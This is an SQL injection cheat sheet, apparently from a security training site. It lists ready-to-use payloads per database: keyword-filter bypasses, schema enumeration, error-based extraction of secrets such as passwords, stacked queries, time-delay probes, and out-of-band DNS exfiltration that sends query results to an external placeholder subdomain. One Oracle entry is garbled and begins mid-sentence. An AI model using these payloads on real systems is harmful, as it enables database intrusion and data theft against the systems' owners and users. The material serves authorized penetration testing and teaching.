### **String concatenation**

You can concatenate together multiple strings to make a single string.



Oracle		'foo'||'bar'

Microsoft	'foo'+'bar'

PostgreSQL	'foo'||'bar'

MySQL		'foo' 'bar' \[Note the space between the two strings]

&#x09;	CONCAT('foo','bar')





### **Substring**

You can extract part of a string, from a specified offset with a specified length. Note that the offset index is 1-based. Each of the following expressions will return the string ba.



Oracle		SUBSTR('foobar', 4, 2)

Microsoft	SUBSTRING('foobar', 4, 2)

PostgreSQL	SUBSTRING('foobar', 4, 2)

MySQL		SUBSTRING('foobar', 4, 2)





### **Comments**

You can use comments to truncate a query and remove the portion of the original query that follows your input.



Oracle		--comment

Microsoft	--comment

&#x09;	/\*comment\*/

PostgreSQL	--comment

&#x09;	/\*comment\*/

MySQL		#comment

&#x09;	-- comment \[Note the space after the double dash]

&#x09;	/\*comment\*/





### **Bypassing filters**

If an application blocks specific keywords or characters, you may still be able to inject SQL using the following techniques. Encoding-based bypasses, such as URL-encoding keywords or using CHAR() to construct strings, are covered separately in Obfuscating attacks using encodings.



SQL keywords are not case-sensitive, so you can vary the case of your input to bypass a filter that blocks a specific keyword. For example, **if SELECT is blocked, try SeLeCT.**



You can also use inline comments in place of whitespace, so that a filter looking for a keyword surrounded by spaces does not match. For example, **SELECT/\*\*/username/\*\*/FROM/\*\*/users.**



On MySQL, you can use versioned comments to hide a keyword from a filter while still having the database execute it. The database runs the contents of a **/\*! ... \*/ comment, so /\*!SELECT\*/ is treated as SELECT.**



### **Database version**

You can query the database to determine its type and version. This information is useful when formulating more complicated attacks.



Oracle		SELECT banner FROM v$version

&#x09;	SELECT version FROM v$instance

Microsoft	SELECT @@version

PostgreSQL	SELECT version()

MySQL		SELECT @@version





### **Database contents**

You can list the tables that exist in the database, and the columns that those tables contain.



Oracle		SELECT \* FROM all\_tables

&#x09;	SELECT \* FROM all\_tab\_columns WHERE table\_name = 'TABLE-NAME-HERE'

Microsoft	SELECT \* FROM information\_schema.tables

&#x09;	SELECT \* FROM information\_schema.columns WHERE table\_name = 'TABLE-NAME-HERE'

PostgreSQL	SELECT \* FROM information\_schema.tables

&#x09;	SELECT \* FROM information\_schema.columns WHERE table\_name = 'TABLE-NAME-HERE'

MySQL		SELECT \* FROM information\_schema.tables

&#x09;	SELECT \* FROM information\_schema.columns WHERE table\_name = 'TABLE-NAME-HERE'





### **Conditional errors**

You can test a single boolean condition and trigger a database error if the condition is true.



Oracle		SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO\_CHAR(1/0) ELSE NULL END FROM dual

Microsoft	SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END

PostgreSQL	1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)

MySQL		SELECT IF(YOUR-CONDITION-HERE,(SELECT table\_name FROM information\_schema.tables),'a')





### **Extracting data via visible error messages**

You can potentially elicit error messages that leak sensitive data returned by your malicious query.



Microsoft	SELECT 'foo' WHERE 1 = (SELECT 'secret')

&#x09;	> Conversion failed when converting the varchar value 'secret' to data type int.



PostgreSQL	SELECT CAST((SELECT password FROM users LIMIT 1) AS int)

&#x09;	> invalid input syntax for integer: "secret"



MySQL		SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))

&#x09;	> XPATH syntax error: '\\secret'





### **Batched (or stacked) queries**

You can use batched queries to execute multiple queries in succession. Note that while the subsequent queries are executed, the results are not returned to the application. Hence this technique is primarily of use in relation to blind vulnerabilities where you can use a second query to trigger a DNS lookup, conditional error, or time delay.



Oracle		Does not support batched queries.

Microsoft	QUERY-1-HERE; QUERY-2-HERE

&#x09;	QUERY-1-HERE QUERY-2-HERE

PostgreSQL	QUERY-1-HERE; QUERY-2-HERE

MySQL		QUERY-1-HERE; QUERY-2-HERE



***Note***

***With MySQL, batched queries typically cannot be used for SQL injection. However, this is occasionally possible if the target application uses certain PHP or Python APIs to communicate with a MySQL database.***





### **Time delays**

You can cause a time delay in the database when the query is processed. The following will cause an unconditional time delay of 10 seconds.



Oracle		dbms\_pipe.receive\_message(('a'),10)

Microsoft	WAITFOR DELAY '0:0:10'

PostgreSQL	SELECT pg\_sleep(10)

MySQL		SELECT SLEEP(10)





### **Conditional time delays**

You can test a single boolean condition and trigger a time delay if the condition is true.



Oracle		SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms\_pipe.receive\_message(('a'),10) ELSE NULL END FROM dual

Microsoft	IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'

PostgreSQL	SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg\_sleep(10) ELSE pg\_sleep(0) END

MySQL		SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')





### **DNS lookup**

You can cause the database to perform a DNS lookup to an external domain. To do this, you will need to use Burp Collaborator to generate a unique Burp Collaborator subdomain that you will use in your attack, and then poll the Collaborator server to confirm that a DNS lookup occurred.



Oracle	

(XXE) vulnerability to trigger a DNS lookup. The vulnerability has been patched but there are many unpatched Oracle installations in existence:



**SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root \[ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual**

The following technique works on fully patched Oracle installations, but requires elevated privileges:



**SELECT UTL\_INADDR.get\_host\_address('BURP-COLLABORATOR-SUBDOMAIN')**



Microsoft	**exec master..xp\_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'**



PostgreSQL	**copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'**



MySQL		The following techniques work on Windows only:



**LOAD\_FILE('\\\\\\\\BURP-COLLABORATOR-SUBDOMAIN\\\\a')**

**SELECT ... INTO OUTFILE '\\\\\\\\BURP-COLLABORATOR-SUBDOMAIN\\a'**





### **DNS lookup with data exfiltration**

You can cause the database to perform a DNS lookup to an external domain containing the results of an injected query. To do this, you will need to use Burp Collaborator to generate a unique Burp Collaborator subdomain that you will use in your attack, and then poll the Collaborator server to retrieve details of any DNS interactions, including the exfiltrated data.



**Oracle		SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root \[ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual**



Microsoft	**declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp\_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')**



PostgreSQL	**create OR replace function f() returns void as $$**

&#x09;	**declare c text;**

&#x09;	**declare p text;**

&#x09;	**begin**

&#x09;	**SELECT into p (SELECT YOUR-QUERY-HERE);**

&#x09;	**c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';**

&#x09;	**execute c;**

&#x09;	**END;**

&#x09;	**$$ language plpgsql security definer;**

&#x09;	**SELECT f();**



MySQL		*The following technique works on Windows only:*

**SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\\\\\BURP-COLLABORATOR-SUBDOMAIN\\a'**

